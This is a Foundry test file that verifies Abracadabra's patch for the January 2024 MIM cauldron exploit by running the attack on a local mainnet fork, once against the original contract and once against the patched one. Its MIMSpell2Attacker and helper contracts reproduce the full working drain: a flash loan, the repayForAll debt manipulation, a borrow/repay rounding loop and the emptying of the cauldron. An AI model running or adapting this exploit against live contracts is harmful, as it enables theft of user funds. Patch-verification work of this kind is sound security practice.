// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Abracadabra MIM cauldron exploit (Jan 2024).
//
// The fix (patch/fix.diff) is Abracadabra's own: CauldronV4 without repayForAll()
// (abracadabra-money-contracts commit f257c00). repayForAll was the only function that
// lowered totalBorrow.elastic without lowering totalBorrow.base. The exploited cauldron
// 0x7259e1... is an EIP-1167 clone that delegatecalls into the CauldronV4 master
// 0xc4113ae1...; the patched runtime in patch/runtime/<master>.hex is the patched master
// source compiled with the on-chain settings, immutables carried over. It is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-01-MIMSpell2_exp --match-path test/MIMSpell2_patch.sol -vv

interface IDegenBoxP {
    function balanceOf(address, address) external view returns (uint256);
    function flashLoan(address borrower, address receiver, address token, uint256 amount, bytes memory data) external;
    function deposit(address token_, address from, address to, uint256 amount, uint256 share)
        external
        payable
        returns (uint256 amountOut, uint256 shareOut);
    function withdraw(address token_, address from, address to, uint256 amount, uint256 share)
        external
        returns (uint256 amountOut, uint256 shareOut);
    function toAmount(address token, uint256 share, bool roundUp) external view returns (uint256);
}

interface ICauldronV4P {
    function addCollateral(address to, bool skim, uint256 share) external;
    function borrow(address to, uint256 amount) external returns (uint256 part, uint256 share);
    function repay(address to, bool skim, uint256 part) external returns (uint256 amount);
    function repayForAll(uint128 amount, bool skim) external returns (uint128);
    function userBorrowPart(address) external view returns (uint256);
    function totalBorrow() external view returns (uint128 elastic, uint128 base);
    function accrue() external;
}

IERC20 constant T_MIM = IERC20(0x99D8a9C45b2ecA8864373A26D1459e3Dff1e17F3);
IUSDT constant T_USDT = IUSDT(0xdAC17F958D2ee523a2206206994597C13D831ec7);
IERC20 constant Crv3_USD_BTC_ETH = IERC20(0xc4AD29ba4B3c580e6D59105FFf484999997675Ff);
IERC20 constant yvCurve_3Crypto_f = IERC20(0x8078198Fc424986ae89Ce4a910Fc109587b6aBF3);
IERC20 constant T_USDC = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
IERC20 constant T_WETH = IERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IDegenBoxP constant DEGENBOX = IDegenBoxP(0xd96f48665a1410C0cd669A88898ecA36B9Fc2cce);
ICauldronV4P constant CAULDRON = ICauldronV4P(0x7259e152103756e1616A77Ae982353c3751A6a90); // clone
address constant CAULDRON_MASTER = 0xC4113Ae18E0d3213c6a06947a2fFC70AD3517c77; // CauldronV4 master (etched)
ICurvePool constant MIM_3LP3CRV = ICurvePool(0x5a6A4D54456819380173272A5E8E9B9904BdF41B);
ICurvePool constant USDT_WBTC_WETH = ICurvePool(0xD51a44d3FaE010294C616388b506AcdA1bfAAE46);
Uni_Pair_V3 constant MIM_USDC = Uni_Pair_V3(0x298b7c5e0770D151e4C5CF6cCA4Dae3A3FFc8E27);
Uni_Pair_V3 constant USDC_WETH = Uni_Pair_V3(0x88e6A0c2dDD26FEEb64F039a2c41296FcB3f5640);
address constant SPECIAL_USER = 0x9445e93057F3f5e3452Ce50fC867b22a48B4d82A;

function borrowers() pure returns (address[] memory users) {
    users = new address[](15);
    users[0] = 0x941ec857134B13c255d6EBEeD1623b1904378De9;
    users[1] = 0x2f2A75279a2AC0C6b64087CE1915B1435b1d3ce2;
    users[2] = 0x577BE3eD9A71E1c355f519BBDF5f09Ba2018b1Cc;
    users[3] = 0xc3Be098f9594E57A3e71f485a53d990FE3961fe5;
    users[4] = 0xEe64495BF9894f6c0A2Df4ac983581AADb87f62D;
    users[5] = 0xe435BEbA6DEE3D6F99392ab9568777EB8165719d;
    users[6] = 0xc0433E26E3D2Ae7D1D80E39a6D58062D1eAA54f5;
    users[7] = 0x2c561aB0Ed33E40c70ea380BaA0dBC1ae75Ccd34;
    users[8] = 0x33D778eD712C8C4AdD5A07baB012d1ce7bb0B4C7;
    users[9] = 0x214BE7eBEc865c25c83DF5B343E45Aa3Bf8Df881;
    users[10] = 0x3B473F790818976d207C2AcCdA42cb432b749451;
    users[11] = 0x48ED01117a130b660272228728e07eF9efe21A30;
    users[12] = 0x7E1C8fEF68a87F7BdDf4ae644Fe4D6e6362F5fF1;
    users[13] = 0xD24cb02BEd630BAA49887168440D90BE8DA6708c;
    users[14] = 0x0aB7999894F36eDe923278d4E898e78085B289e6;
}

/// The DeFiHackLabs attack from test/MIMSpell2_exp.sol (the same calls as the Playground's
/// MIMSpell2Drain), moved into its own contract so it can run against both versions.
contract MIMSpell2Attacker {
    function run() external {
        T_MIM.approve(address(DEGENBOX), type(uint256).max);
        T_MIM.approve(address(MIM_3LP3CRV), type(uint256).max);
        T_USDT.approve(address(USDT_WBTC_WETH), type(uint256).max);
        Crv3_USD_BTC_ETH.approve(address(yvCurve_3Crypto_f), type(uint256).max);
        yvCurve_3Crypto_f.approve(address(DEGENBOX), type(uint256).max);

        DEGENBOX.flashLoan(address(this), address(this), address(T_MIM), 300_000 * 1e18, "");

        MIM_3LP3CRV.exchange_underlying(0, 2, 4_300_000 * 1e18, 0);
        MIM_USDC.swap(address(this), true, 100_000 * 1e18, 75_212_254_740_446_025_735_711, "");
        USDC_WETH.swap(
            address(this), true, int256(T_USDC.balanceOf(address(this))), 1_567_565_235_711_739_205_094_520_276_811_199, ""
        );
    }

    function onFlashLoan(address, address, uint256, uint256 fee, bytes calldata) external returns (bytes32) {
        (uint128 elastic,) = CAULDRON.totalBorrow();
        uint128 amount = uint128(uint128(elastic + uint128(50e18)) - uint128(240_000 * 1e18));

        DEGENBOX.deposit(address(T_MIM), address(this), address(DEGENBOX), amount, 0);
        T_MIM.transfer(address(CAULDRON), 240_000 * 1e18);
        CAULDRON.repayForAll(uint128(240_000 * 1e18), true);

        address[] memory users = borrowers();
        for (uint256 i; i < users.length; ++i) {
            uint256 borrowPart = CAULDRON.userBorrowPart(users[i]);
            if (borrowPart > 0) CAULDRON.repay(users[i], true, borrowPart);
        }
        uint256 specialPart = CAULDRON.userBorrowPart(SPECIAL_USER);
        CAULDRON.repay(SPECIAL_USER, true, specialPart - 100);
        for (uint8 j; j < 3; ++j) {
            CAULDRON.repay(SPECIAL_USER, true, 1);
        }
        (elastic,) = CAULDRON.totalBorrow();
        require(elastic == 0);

        MIM_3LP3CRV.exchange_underlying(0, 3, 2000 * 1e18, 0);
        uint256[3] memory amounts;
        amounts[0] = T_USDT.balanceOf(address(this));
        (bool success,) = address(USDT_WBTC_WETH).call(abi.encodeWithSelector(bytes4(0x4515cef3), amounts, 0));
        require(success);
        (success,) = address(yvCurve_3Crypto_f).call(
            abi.encodeWithSelector(bytes4(0xb6b55f25), Crv3_USD_BTC_ETH.balanceOf(address(this)))
        );
        require(success);

        uint256 depositAmount = yvCurve_3Crypto_f.balanceOf(address(this));
        DEGENBOX.deposit(address(yvCurve_3Crypto_f), address(this), address(CAULDRON), depositAmount, 0);

        MIMSpell2PatchHelper helper = new MIMSpell2PatchHelper();
        helper.exploit();

        CAULDRON.addCollateral(address(this), true, depositAmount - 100);
        CAULDRON.borrow(address(this), DEGENBOX.balanceOf(address(T_MIM), address(CAULDRON)));
        DEGENBOX.withdraw(address(T_MIM), address(this), address(this), DEGENBOX.balanceOf(address(T_MIM), address(this)), 0);

        T_MIM.transfer(address(DEGENBOX), 300_000 * 1e18 + fee);
        return keccak256("ERC3156FlashBorrower.onFlashLoan");
    }

    function uniswapV3SwapCallback(int256 amount0Delta, int256, bytes calldata) external {
        if (msg.sender == address(MIM_USDC)) {
            T_MIM.transfer(address(MIM_USDC), uint256(amount0Delta));
        } else {
            T_USDC.transfer(address(USDC_WETH), uint256(amount0Delta));
        }
    }
}

contract MIMSpell2PatchHelper {
    function exploit() external {
        CAULDRON.addCollateral(address(this), true, 100);
        CAULDRON.borrow(address(this), 1);
        for (uint8 i; i < 90; ++i) {
            CAULDRON.borrow(address(this), 1);
            CAULDRON.repay(address(this), true, 1);
        }
        CAULDRON.repay(address(this), true, 1);
    }
}

contract MIMSpell2PatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xc4113ae18e0d3213c6a06947a2ffc70ad3517c77.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 19_118_659);
        vm.label(address(T_MIM), "MIM");
        vm.label(address(DEGENBOX), "DegenBox");
        vm.label(address(CAULDRON), "CauldronV4 (clone)");
        vm.label(CAULDRON_MASTER, "CauldronV4 (master)");
    }

    function _applyPatch() internal {
        vm.etch(CAULDRON_MASTER, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// CREATE2: the fork state already has code at this test contract's first CREATE address.
    function _deployAttacker() internal returns (MIMSpell2Attacker) {
        return new MIMSpell2Attacker{salt: bytes32(uint256(0x4d494d))}();
    }

    function _cauldronMim() internal view returns (uint256) {
        return DEGENBOX.toAmount(address(T_MIM), DEGENBOX.balanceOf(address(T_MIM), address(CAULDRON)), false);
    }

    /// Control: on the original master the attack empties the cauldron's MIM.
    function test_vulnerable_cauldronDrained() public {
        uint256 before = _cauldronMim();
        MIMSpell2Attacker attacker = _deployAttacker();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: cauldron MIM before", before, 18);
        emit log_named_decimal_uint("vulnerable: cauldron MIM after", _cauldronMim(), 18);
        emit log_named_decimal_uint("vulnerable: attacker WETH", T_WETH.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker MIM", T_MIM.balanceOf(address(attacker)), 18);
        assertGt(before, 4_700_000 ether, "cauldron held ~4.75M MIM");
        assertLt(_cauldronMim(), 1 ether, "vulnerable cauldron should be emptied");
        assertGt(T_WETH.balanceOf(address(attacker)), 1_800 ether, "attacker should end with ~1,807 WETH");
    }

    /// Patched: the same attack reverts at repayForAll; the cauldron keeps its MIM and its debt book.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 before = _cauldronMim();
        (uint128 elasticBefore, uint128 baseBefore) = CAULDRON.totalBorrow();
        MIMSpell2Attacker attacker = _deployAttacker();

        vm.expectRevert(bytes(""));
        attacker.run();

        (uint128 elasticAfter, uint128 baseAfter) = CAULDRON.totalBorrow();
        emit log_named_decimal_uint("patched: cauldron MIM before", before, 18);
        emit log_named_decimal_uint("patched: cauldron MIM after", _cauldronMim(), 18);
        emit log_named_decimal_uint("patched: totalBorrow.elastic", elasticAfter, 18);
        emit log_named_decimal_uint("patched: totalBorrow.base", baseAfter, 18);
        assertEq(_cauldronMim(), before, "cauldron MIM untouched");
        assertEq(elasticAfter, elasticBefore, "elastic untouched");
        assertEq(baseAfter, baseBefore, "base untouched");
        assertEq(T_WETH.balanceOf(address(attacker)), 0, "no WETH profit");
        assertEq(T_MIM.balanceOf(address(attacker)), 0, "no MIM profit");
    }

    /// Patched: the selector is gone, called directly it reverts too.
    function test_patched_repayForAllRemoved() public {
        _applyPatch();
        vm.expectRevert(bytes(""));
        CAULDRON.repayForAll(1, true);
    }

    /// Without repayForAll, repaying every borrower part by part (the attack's next step) keeps
    /// elastic >= base: the debt can no longer reach elastic == 0 with parts outstanding.
    function test_patched_repayingEveryBorrowerLeavesDebtBacked() public {
        _applyPatch();
        (uint128 elastic0, uint128 base0) = CAULDRON.totalBorrow();
        deal(address(T_MIM), address(this), uint256(elastic0) + 1_000 ether);
        T_MIM.approve(address(DEGENBOX), type(uint256).max);
        DEGENBOX.deposit(address(T_MIM), address(this), address(DEGENBOX), uint256(elastic0) + 1_000 ether, 0);

        address[] memory users = borrowers();
        for (uint256 i; i < users.length; ++i) {
            uint256 part = CAULDRON.userBorrowPart(users[i]);
            if (part > 0) CAULDRON.repay(users[i], true, part);
        }
        uint256 specialPart = CAULDRON.userBorrowPart(SPECIAL_USER);
        CAULDRON.repay(SPECIAL_USER, true, specialPart - 100);
        for (uint8 j; j < 3; ++j) {
            CAULDRON.repay(SPECIAL_USER, true, 1);
        }
        (uint128 elastic, uint128 base) = CAULDRON.totalBorrow();
        emit log_named_decimal_uint("patched: elastic at fork", elastic0, 18);
        emit log_named_decimal_uint("patched: base at fork", base0, 18);
        emit log_named_uint("patched: elastic left (wei)", elastic);
        emit log_named_uint("patched: base left (parts)", base);
        assertGt(base, 0, "parts remain");
        assertGt(elastic, 0, "attack's require(elastic == 0) cannot be met");
        assertGe(elastic, base, "every remaining part is still backed by >= 1 wei of debt");
    }

    /// The patch keeps the cauldron working: an honest user posts collateral, borrows, and repays;
    /// a third party can still repay another borrower's debt; elastic and base move together.
    function test_patched_borrowAndRepayStillWork() public {
        _applyPatch();
        CAULDRON.accrue();
        (uint128 e0, uint128 b0) = CAULDRON.totalBorrow();

        deal(address(T_MIM), address(this), 1_000_000 ether);
        T_MIM.approve(address(DEGENBOX), type(uint256).max);
        T_MIM.approve(address(MIM_3LP3CRV), type(uint256).max);
        T_USDT.approve(address(USDT_WBTC_WETH), type(uint256).max);
        Crv3_USD_BTC_ETH.approve(address(yvCurve_3Crypto_f), type(uint256).max);
        yvCurve_3Crypto_f.approve(address(DEGENBOX), type(uint256).max);

        // 1. a third party repays half of an existing borrower's parts
        address user = borrowers()[0];
        uint256 userPart = CAULDRON.userBorrowPart(user);
        DEGENBOX.deposit(address(T_MIM), address(this), address(DEGENBOX), 10_000 ether, 0);
        uint256 paid = CAULDRON.repay(user, true, userPart / 2);
        (uint128 e1, uint128 b1) = CAULDRON.totalBorrow();
        assertEq(CAULDRON.userBorrowPart(user), userPart - userPart / 2, "user's parts reduced");
        assertEq(b0 - b1, userPart / 2, "base reduced by the repaid parts");
        assertEq(e0 - e1, paid, "elastic reduced by exactly the MIM paid");

        // 2. an honest user gets yvCurve-3Crypto collateral (same route as the PoC) and posts it
        MIM_3LP3CRV.exchange_underlying(0, 3, 2000 ether, 0);
        uint256[3] memory amounts;
        amounts[0] = T_USDT.balanceOf(address(this));
        (bool ok,) = address(USDT_WBTC_WETH).call(abi.encodeWithSelector(bytes4(0x4515cef3), amounts, 0));
        require(ok, "add_liquidity");
        (ok,) = address(yvCurve_3Crypto_f).call(
            abi.encodeWithSelector(bytes4(0xb6b55f25), Crv3_USD_BTC_ETH.balanceOf(address(this)))
        );
        require(ok, "yvault deposit");
        uint256 coll = yvCurve_3Crypto_f.balanceOf(address(this));
        (, uint256 collShare) = DEGENBOX.deposit(address(yvCurve_3Crypto_f), address(this), address(CAULDRON), coll, 0);
        CAULDRON.addCollateral(address(this), true, collShare);

        // 3. borrow 500 MIM against it
        uint256 boxBefore = DEGENBOX.balanceOf(address(T_MIM), address(this));
        (uint256 part,) = CAULDRON.borrow(address(this), 500 ether);
        (uint128 e2, uint128 b2) = CAULDRON.totalBorrow();
        assertEq(DEGENBOX.toAmount(address(T_MIM), DEGENBOX.balanceOf(address(T_MIM), address(this)) - boxBefore, false), 500 ether, "500 MIM credited");
        assertEq(b2 - b1, part, "base grows by the new parts");
        assertEq(e2 - e1, 500 ether, "elastic grows by the 500 MIM borrowed (this cauldron charges no opening fee)");

        // 4. repay the whole loan
        DEGENBOX.deposit(address(T_MIM), address(this), address(DEGENBOX), 1_000 ether, 0);
        uint256 repaid = CAULDRON.repay(address(this), true, part);
        (uint128 e3, uint128 b3) = CAULDRON.totalBorrow();
        assertEq(CAULDRON.userBorrowPart(address(this)), 0, "loan fully repaid");
        assertEq(b3, b1, "base back to before the loan");
        assertEq(e2 - e3, repaid, "elastic reduced by exactly the MIM repaid");

        emit log_named_decimal_uint("patched: MIM paid for half of a borrower's debt", paid, 18);
        emit log_named_decimal_uint("patched: yvCurve-3Crypto collateral posted", coll, 18);
        emit log_named_decimal_uint("patched: MIM owed for the 500 MIM loan", e2 - e1, 18);
        emit log_named_decimal_uint("patched: MIM repaid", repaid, 18);
    }
}
